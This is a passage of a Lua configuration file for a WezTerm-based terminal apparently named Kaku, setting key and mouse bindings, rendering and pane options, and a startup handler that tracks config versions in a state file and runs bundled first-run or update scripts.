    key = '4',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(3),
  },
  {
    key = '5',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(4),
  },
  {
    key = '6',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(5),
  },
  {
    key = '7',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(6),
  },
  {
    key = '8',
    mods = 'CMD',
    action = wezterm.action.ActivateTab(7),
  },
  {
    key = '9',
    mods = 'CMD',
    -- The last tab, as in Safari and Chrome.
    action = wezterm.action.ActivateTab(-1),
  },

  -- Command Input
  -- Cmd+Enter: newline without execute. Shift+Enter is handled protocol-awarely
  -- in Kaku (Kitty CSI u / modifyOtherKeys when negotiated by the active TUI,
  -- newline fallback otherwise).
  {
    key = 'Enter',
    mods = 'CMD',
    action = wezterm.action.SendString('\n'),
  },

  -- Cmd+Shift+Enter: Toggle Pane Zoom (Maximize active pane)
  {
    key = 'Enter',
    mods = 'CMD|SHIFT',
    action = wezterm.action.TogglePaneZoomState,
  },

  -- Cmd+Shift+S: Toggle split direction (horizontal <-> vertical)
  {
    key = 'S',
    mods = 'CMD|SHIFT',
    action = wezterm.action.TogglePaneSplitDirection,
  },

  -- Cmd+Ctrl+Arrows: Resize panes
  {
    key = 'LeftArrow',
    mods = 'CMD|CTRL',
    action = wezterm.action.AdjustPaneSize { 'Left', 5 },
  },
  {
    key = 'RightArrow',
    mods = 'CMD|CTRL',
    action = wezterm.action.AdjustPaneSize { 'Right', 5 },
  },
  {
    key = 'UpArrow',
    mods = 'CMD|CTRL',
    action = wezterm.action.AdjustPaneSize { 'Up', 5 },
  },
  {
    key = 'DownArrow',
    mods = 'CMD|CTRL',
    action = wezterm.action.AdjustPaneSize { 'Down', 5 },
  },


} end)()

-- ===== Mouse Bindings =====
-- Copy on select (equivalent to Kitty's copy_on_select)
-- config.copy_on_select = false -- uncomment to disable copy and toast on selection
config.mouse_bindings = {
  {
    event = { Up = { streak = 1, button = 'Left' } },
    mods = 'NONE',
    action = wezterm.action.CompleteSelection('ClipboardAndPrimarySelection'),
  },
  {
    event = { Up = { streak = 1, button = 'Left' } },
    mods = 'CMD',
    action = wezterm.action.OpenLinkAtMouseCursor,
  },
}

-- ===== Rendering & Performance =====
config.enable_scroll_bar = false
config.enable_kitty_keyboard = true
config.front_end = 'WebGpu'
config.webgpu_power_preference = 'LowPower'
config.animation_fps = 60
config.max_fps = 120
config.status_update_interval = 1000

-- ===== Pane Layout & Focus =====
-- Split pane gap: gutter = 1 + 2*gap cells, giving ~40px padding on each side
config.split_pane_gap = 2

-- Inactive panes: No dimming (consistent background)
config.inactive_pane_hsb = {
  saturation = 1.0,
  brightness = 1.0,
}

-- Prevent accidental clicks when focusing panes
config.swallow_mouse_click_on_pane_focus = true
config.swallow_mouse_click_on_window_focus = true

-- ===== First Run Experience & Config Version Check =====
wezterm.on('gui-startup', function()
  tool_probes.hint_warmup_until_secs = now_secs() + tool_probes.hint_startup_grace_secs
  runtime_cwd_warmup_until_secs = now_secs() + runtime_cwd_startup_grace_secs

  local function read_current_config_version()
    local candidates = {
      wezterm.executable_dir:gsub("MacOS/?$", "Resources") .. "/config_version.txt",
      wezterm.executable_dir .. "/../../assets/shell-integration/config_version.txt",
    }

    for _, path in ipairs(candidates) do
      local version_file = io.open(path, "r")
      if version_file then
        local raw = version_file:read("*all")
        version_file:close()

        if raw then
          local version = tonumber(raw:match("%d+"))
          if version then
            return version
          end
        end
      end
    end

    wezterm.log_error("Failed to resolve bundled config version; falling back to v15")
    return 15
  end

  local current_version = read_current_config_version()

  local state_file = kaku_config_dir .. "/state.json"
  local is_first_run = false
  local needs_update = false

  local function ensure_state_dir()
    os.execute(string.format("mkdir -p %q", kaku_config_dir))
  end

  local function write_state(version, state)
    ensure_state_dir()
    state = type(state) == "table" and state or {}
    state.config_version = version
    local geometry = state.window_geometry
    local managed_shell = state.managed_shell
    local encoded = nil
    local ok, value = pcall(wezterm.json_encode, state)
    if ok and type(value) == "string" and value ~= "" then
      encoded = value
    end

    local wf = io.open(state_file, "w")
    if wf then
      if encoded then
        wf:write(encoded .. "\n")
      else
        -- Manual JSON fallback when json_encode is unavailable.
        -- Include geometry if present so state is not lost.
        if geometry and geometry.width and geometry.height and managed_shell then
          wf:write(string.format(
            '{\n  "config_version": %d,\n  "managed_shell": "%s",\n  "window_geometry": {\n    "width": %d,\n    "height": %d\n  }\n}\n',
            version, managed_shell, geometry.width, geometry.height))
        elseif geometry and geometry.width and geometry.height then
          wf:write(string.format(
            '{\n  "config_version": %d,\n  "window_geometry": {\n    "width": %d,\n    "height": %d\n  }\n}\n',
            version, geometry.width, geometry.height))
        elseif managed_shell then
          wf:write(string.format(
            '{\n  "config_version": %d,\n  "managed_shell": "%s"\n}\n',
            version, managed_shell))
        else
          wf:write(string.format('{\n  "config_version": %d\n}\n', version))
        end
      end
      wf:close()
    end
  end

  local user_version = nil
  local managed_shell = nil
  local persisted_state = nil
  local state_file_exists = false
  local loaded_legacy_state = false
  local sf = io.open(state_file, "r")
  if not sf and kaku_config_dir ~= kaku_state_dir then
    -- Pre-XDG releases stored state at ~/.config/kaku regardless of
    -- XDG_CONFIG_HOME. Fall back so existing users are not re-onboarded;
    -- the next write_state migrates the data to the XDG location.
    sf = io.open(kaku_state_dir .. "/state.json", "r")
    loaded_legacy_state = sf ~= nil
  end
  if sf then
    state_file_exists = true
    local raw_state = sf:read("*all")
    sf:close()
    if raw_state and raw_state ~= "" then
      local ok, state = pcall(wezterm.json_parse, raw_state)
      if ok and type(state) == "table" then
        persisted_state = state
        user_version = tonumber(state.config_version)
        if state.managed_shell == 'zsh' or state.managed_shell == 'fish' then
          managed_shell = state.managed_shell
        end
      end
    end
  end

  if not state_file_exists then
    is_first_run = true
  elseif user_version == nil then
    -- A GUI window writer or interrupted shell setup may have created useful
    -- state without completing initialization. Keep it incomplete so first
    -- run retries instead of manufacturing a successful current version.
    is_first_run = true
  elseif user_version < current_version then
    needs_update = true
  end

  if loaded_legacy_state and user_version ~= nil then
    -- Move the complete legacy object to XDG, including fields introduced by
    -- newer writers that this bundled config does not know about.
    write_state(user_version, persisted_state)
  end

  if is_first_run then
    -- First run experience
    ensure_state_dir()

    local resource_dir = wezterm.executable_dir:gsub("MacOS/?$", "Resources")
    local first_run_script = resource_dir .. "/first_run.sh"

    -- Fallback for dev environment
    local f_script = io.open(first_run_script, "r")
    if not f_script then
      first_run_script = wezterm.executable_dir .. "/../../assets/shell-integration/first_run.sh"
    else
      f_script:close()
    end

    wezterm.mux.spawn_window {
      args = { 'bash', first_run_script },
      width = 106,
      height = 22,
    }
    return
  end

  if needs_update then
    -- Apply incremental config updates on version upgrades
    local resource_dir = wezterm.executable_dir:gsub("MacOS/?$", "Resources")
    local update_script = resource_dir .. "/check_config_version.sh"

    -- Fallback for dev environment
    local u_script = io.open(update_script, "r")
    if not u_script then
      update_script = wezterm.executable_dir .. "/../../assets/shell-integration/check_config_version.sh"
    else
      u_script:close()
    end

    wezterm.mux.spawn_window {
      args = { 'bash', update_script },
      width = 106,
      height = 22,
    }
    return
  end

  -- An ordinary launch opens no window here: the Rust startup restores the
  -- previous session, waits for a Finder request, or opens the default tab, and
  -- a tab spawned from this handler runs before it can tell which one applies.
end)

return config
